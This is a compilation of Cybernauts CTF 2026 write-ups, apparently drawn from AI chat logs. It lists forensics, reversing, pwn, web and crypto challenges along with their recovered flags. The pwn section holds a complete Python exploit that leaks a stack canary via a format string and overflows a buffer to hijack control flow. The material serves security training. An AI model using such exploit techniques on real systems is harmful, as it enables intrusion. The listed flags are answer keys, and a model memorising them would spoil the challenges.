# Cybernauts CTF 2026 Writeups

This document compiles the recovered problem statements, flags, and exploit scripts from the Cybernauts CTF 2026, extracted directly from AI chat logs.

---

## 🔍 Forensics & Incident Response

### HelixCorp Engagement
**Points:** 50
**Flag:** `CYBERNAUTS{R3dy_F0r_H3l1xC0rp}`

**Description:**
HelixCorp Legal has engaged our DFIR team following a severe data breach linked to the workstation of Marcus Hale, a former Senior Security Analyst. Your mandate is to conduct a forensic analysis of the preserved live workstation image to establish the method of exfiltration, bypass any anti-forensic measures, and provide legally admissible proof of the theft.

### Ego Trip Series
This was a multi-part forensics challenge involving the workstation of a rogue employee, Ellis Vance.

#### Base Challenge
**Points:** 50
**Author:** or3ki_01xs
**Flag:** `CYBERNAUTS{Ellis_Arch_Pass2024}`

**Description:**
Ellis Vance, our former Tier-3 Infrastructure Architect, has resigned. He wasn't quiet about it. He frequently mocked the incident response team, calling them "script kiddies who just click buttons."

#### The Calling Card
**Points:** 454
**Flag:** `CYBERNAUTS{FLAG1_C4tch_me_!f_y0u_c4n}`
**Description:** Recover the flag left behind in the execution logs.

#### Shredded Evidence
**Points:** 464
**Flag:** `CYBERNAUTS{Sysinternals_Sdelete}`
**Description:** Find out the exact product name of the tool used by the suspect for wiped files.

#### The Ghost Job
**Points:** 454 / 490
**Flag:** *(Solved, flag not recorded in logs)*
**Description:** Find out the Job's name and the location of the payload that the suspect staged. 
*(Note: Analysis was performed looking for BITS jobs and staging payloads).*

#### The Void
**Points:** 464
**Flag:** *(Unsolved)*
**Description:** A decoded text file was created and subsequently deleted from the Public folder. Recover its exact filename from the file system (Only file name).

### Phantom Ledger Series
A massive multi-part digital forensics investigation requiring recovery of flags scattered throughout the system.
- **Evidence Recovery I (500 pts):** Establish the first milestone of the investigation by recovering the first flag from the system. *(Solved)*
- **Evidence Recovery II (500 pts):** Locate the second flag hidden within the workstation's filesystem. *(Solved)*
- **Evidence Recovery III (496 pts):** Locate the third flag by analyzing bit more. *(Solved)*
- **The Final Resolution (498 pts):** Extract the ultimate secret hidden deep within the primary evidence to resolve the case. *(Solved)*

---

## ⚙️ Reverse Engineering

### magic decoder ring
**Points:** 496
**Author:** gr007
**Flag:** `CYBERNAUTS{d3c0d3r_r1ng_unl0cks_th3_s3cr3t}`

**Description:**
Remember those cheap plastic decoder rings they used to put in cereal boxes? You'd turn the dial, line up the secret symbols, and decode hidden messages printed on the back of the box? Well, this binary is exactly like that — except digital!
This program has a built-in "decoder ring" that applies a secret incantation to your input. Twist the ring to just the right position and it reveals the prize.

### chameleon
**Points:** 257
**Author:** gr007
**Flag:** *(Unsolved)*
**Description:** A chameleon is a lizard that changes its skin color to blend in with its surroundings.

---

## 💥 Binary Exploitation (Pwn)

### pwn_birdcage
**Flag:** `CYBERNAUTS{b1rdc4g3_parr0t}`

**Description:**
A format string vulnerability paired with a buffer overflow to bypass the stack canary and execute a ROP chain to a `tweet` function.

**Exploit Script:**
```python
import sys
import socket
import struct
import subprocess

# Helper functions for binary interaction
def recvuntil(conn, delim, is_socket=True):
    buf = b""
    while not buf.endswith(delim):
        if is_socket:
            chunk = conn.recv(1)
        else:
            chunk = conn.stdout.read(1)
        if not chunk:
            break
        buf += chunk
    return buf

def sendall(conn, data, is_socket=True):
    if is_socket:
        conn.sendall(data)
    else:
        conn.stdin.write(data)
        conn.stdin.flush()

def main():
    if len(sys.argv) > 1 and sys.argv[1] == 'remote':
        host = "103.213.38.195"
        port = 8052
        print(f"[*] Connecting to remote: {host}:{port}")
        conn = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        conn.connect((host, port))
        is_socket = True
    else:
        print("[*] Running local binary")
        conn = subprocess.Popen(
            ['/home/sakib/Downloads/pwn/challenge'],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            cwd='/home/sakib/Downloads/pwn',
            bufsize=0
        )
        is_socket = False

    # 1. Read the first prompt
    prompt1 = recvuntil(conn, b"Chirp> ", is_socket)
    print(f"[+] Received prompt 1: {repr(prompt1)}")

    # 2. Send format string to leak canary and return address
    fmt = b"%17$p.%19$p\n"
    sendall(conn, fmt, is_socket)

    # 3. Read the leak line and the next prompt
    leak_line = recvuntil(conn, b"\n", is_socket).strip()
    print(f"[+] Leak line: {repr(leak_line)}")
    
    prompt2 = recvuntil(conn, b"Chirp> ", is_socket)
    print(f"[+] Received prompt 2: {repr(prompt2)}")

    # Parse leaked canary and return address
    try:
        canary_str, ret_str = leak_line.decode().split('.')
        canary = int(canary_str, 16)
        ret_addr = int(ret_str, 16)
    except Exception as e:
        print(f"[-] Failed to parse leaks: {e}")
        return

    print(f"[+] Leaked Canary: {hex(canary)}")
    print(f"[+] Leaked Return Address: {hex(ret_addr)}")

    # Calculate base address and tweet address
    base_addr = ret_addr - 0x146d
    tweet_addr = base_addr + 0x1296
    print(f"[+] Calculated Base Address: {hex(base_addr)}")
    print(f"[+] Calculated Tweet Address: {hex(tweet_addr)}")

    # 4. Construct payload (Offset from buffer to canary is 72 bytes)
    padding = b"A" * 72
    payload = padding
    payload += struct.pack("<Q", canary)
    payload += b"B" * 8  # Saved RBP
    payload += struct.pack("<Q", tweet_addr)  # Return address (tweet)
    payload += b"\n"

    print(f"[*] Sending payload of length {len(payload)}")
    sendall(conn, payload, is_socket)

    # 5. Read output (should contain the flag)
    if is_socket:
        conn.settimeout(2.0)
        try:
            flag_data = conn.recv(4096)
            print(f"[+] Received response:\n{flag_data.decode(errors='replace')}")
        except socket.timeout:
            print("[-] Socket timeout waiting for flag")

if __name__ == '__main__':
    main()
```

---

## 🌐 Web & AI Challenges

### Master Of Networking
**Points:** 488
**Author:** abbishal
**Description:**
Networking is the backbone of the digital age. without it, your code is just screaming into an empty void. I know you usually look away when the routing tables get complicated, so I went ahead and spun up a playground for you. You can try to actually learn how things talk to each other under the hood... or you can just stick into what you are actually good at and find your own way.

### DevPass
**Points:** 150
**Author:** abbishal
**Description:**
We are hosting an exclusive, closed-door conference for top-tier developers. There are no admission fees or public ticket sales, as attendance is strictly invite-only. If you belong on the guest list, access our registration portal below to claim your complimentary pass and secure your spot.

### Nexus Analytics
**Points:** 499
**Author:** 0xmaheer
**Description:**
Nexus Analytics is a cloud-based analytics platform offering real-time data insights through an intelligent agent interface.

### Arbiter
**Points:** 500
**Author:** 0xmaheer
**Description:**
Arbiter is an AI-powered text compliance service that classifies submissions against protected content policies using advanced language models.

---

## 🧩 Miscellaneous & Cryptography

### Ten of Hearts
**Points:** 100
**Author:** Bl4ckf1sh
**Description:**
Hatter is dead. The entire Beach is under suspicious circumstances, and everyone is shocked. Aguni has taken charge by force. Amidst this nightmare, the Ten of Hearts game officially begins. A girl has been found murdered. The rules are simple: Find the witch and burn in the fire of judgment. 192 players. 120 minutes. Time is running out. Tick tock, tick tock...

### Vermillion Gate
**Points:** 500
**Author:** Bl4ckf1sh
**Description:**
During a massive DDoS attack utilizing the HTTP/2 Rapid Reset vulnerability (CVE-2023-44487), a subtle exfiltration occurred. The attacker embedded a complete database within the cancelled streams. Reassemble the exfiltrated SQLite database from the HAR file, recover the AES key from the tampered rows, and decrypt the final payload.

### The Republic of South Africa
**Points:** 500
**Description:** What is a CTF without the Republic of South Africa??
